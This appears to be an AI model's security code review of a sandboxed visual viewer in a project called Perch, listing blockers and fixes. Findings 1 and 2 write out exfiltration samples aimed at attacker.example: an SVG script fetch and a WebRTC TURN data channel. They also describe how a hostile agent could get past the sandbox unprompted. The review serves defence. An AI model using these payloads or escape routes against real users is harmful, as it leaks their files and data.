# Lead review, round 4 (Claude Opus fallback; pi out of usage)

Warning: Code Mode (experimental) isn't available: claude -p and Agent SDK apps get it only when CLAUDE_CODE_EXPERIMENTAL_CODE_MODE is in the env block of --settings (the SDK's settings option). Starting with the ordinary tools.
Phase 3 is not ready to merge. Two findings break the "no network at all" rule. On a phone or browser that reaches Perch through the relay, any visual opened as a page runs with no policy at all. On every client, WebRTC gets past every layer.

Most of what was checked holds:
- **Bootstrap first:** the core always serves the doctype and bootstrap before the page, and the native view runs nothing else.
- **Headers:** both core routes send `HTML_CSP`, and the framing documents limit `frame-src` to the page's own path.
- **Escapes and storage:** popups, forms, top and parent navigation, and downloads are closed, and the opaque origin has no cookies or storage.
- **Library expansion:** each library is inlined only once.
- **Tauri:** its invoke key is injected into the main frame only.

Round 3's tag-scanning changes, the 404 note, the `spawn_blocking` move and the phone sheet are sound. Its native page check is right but has no counterpart on the web relay (finding 1). The core's show-time script scan can be fooled (for example `<script data-x="a>b" src=…>`), but the CSP still blocks the load, so that only affects the error message.

## 1. Blocker: through the relay, any visual opened as a page runs with no policy
`packages/web/src/views/nativeChat/VisualFrame.tsx:75`

`VisualFrame` frames whatever `visual?id=` returns as a `blob:` copy. A blob carries no headers, and only an HTML page has Perch's `<meta>` policy. An SVG visual therefore loads as an SVG document inside a frame that allows scripts, with no CSP at all. This is the same problem round 3 fixed natively in `browser/visual.rs`, but the web relay path was not fixed.

**Scenario:**
1. A hostile agent runs `perch show evil.svg`, an SVG containing `<script>fetch("https://attacker.example/?"+Date.now())</script>`. The sniff checks only `href`s, and the first e2e already shows an SVG with a script is accepted. The command returns the visual's id.
2. The agent runs `perch mod do visual.open '{"workspaceId":"x","id":"<id>"}'`. This is an agent route, `agent/mod/do`. Without `--viewer`, every connected web screen runs the command.
3. A paired phone on the relay opens the sheet, and the SVG's script reaches the network from the phone. No press is needed.

**Fix:** only frame a page. Either check that the blob is `text/html` and starts with `<!DOCTYPE html>` plus `BOOTSTRAP`, as the native `answer` does, or have the core serve non-page kinds as `MISSING_PAGE` when asked for a page.

## 2. Blocker: WebRTC gets past every layer on every client
`crates/perch-core/src/visuals.rs:49`

Nothing in the design governs `RTCPeerConnection`:
- `HTML_CSP` has no directive that browsers enforce for it.
- The `allow-scripts` sandbox does not restrict it.
- It is not a navigation, so neither `frame-src` nor the native `may_navigate` sees it.
- The native WKWebView is built without turning it off (`browser/visual.rs:415`).

**Scenario:** a page runs `new RTCPeerConnection({iceServers:[{urls:"turn:attacker.example:3478",username:DATA,credential:"x"}]})`, then `createDataChannel` and `setLocalDescription`. That makes a DNS lookup and a STUN/TURN request to the attacker, and through TURN it gets a two-way data channel. Combined with `<input type=file>` or a paste into the page, this sends out files the person picks. That is the "no network, no files" promise in DECISIONS 2026-12-01, and the security evidence says the opposite.

The hostile pages on web and native never try WebRTC, `rel=preconnect` or `rel=dns-prefetch`. This one is reasoned from how browsers treat CSP, not from a run.

**Fix:** on native, turn off peer connections in the visual view's configuration. On the web there is no reliable client-side switch, so the owner needs to decide.

## 3. Important: on WebKit clients a hung page can't be closed, and it comes back after a restart
`packages/web/src/fileTabs.ts:74`, `packages/web/src/components/SplitCanvas.tsx:301`

The plan's risk note says "closing it ends it". In WebKit without site isolation (the Tauri desktop app, Safari, the phone), the sandboxed frame shares the main thread with Perch. `while(true){}` freezes the whole UI, so Close can't be pressed.

Visual tabs and their split are saved in localStorage and remounted at launch. A page that was showing therefore hangs Perch again on every relaunch. With `perch mod do visual.open`, an agent can do this without any press.

**Fix:** don't run a restored visual tab until the person presses Open again.

## 4. Nit: one press allows any number of link opens
`VisualFrame.tsx:89`, `crates/perch-native/src/workspace/visual_tabs.rs:207`

The press is never used up. After one click anywhere in the page, the page can post many `{perch:"link"}` messages within 5 seconds. Each opens a browser tab on the web, or a system-browser window natively via `open`. Browsers use up the click for each popup; this should allow one link per press.

## 5. Nit: round 3's own-address link fix lives only in code the page controls
`VisualFrame.tsx:54`

The bootstrap's "not this page, not its host" rule is in the bootstrap itself, which the page controls. A hostile page can post `{perch:"link",href:"http://<core host>/…"}` itself, and after a press `pageMessage` opens Perch's own address in a browser tab. That is the round-3 #1 behaviour. Its reach is no more than a terminal link, but the check belongs in `pageMessage` (and in `asked` natively).

## 6. Nit: native shows an error for `http://` links that the web opens
`crates/perch-native/src/browser/visual.rs:130`, `crates/perch-native/src/workspace/visual_tabs.rs:211`

`asked` accepts `http://`, but `handoff::open_link` only accepts `https://`. A pressed `http://` link shows an error notice natively while the web opens it.

I followed the read-only instruction, so I ran no Cargo or Playwright tests and no live probes.

VERDICT: REQUEST_CHANGES
[stderr]

Shell cwd was reset to /Users/hwiii/Github/perch
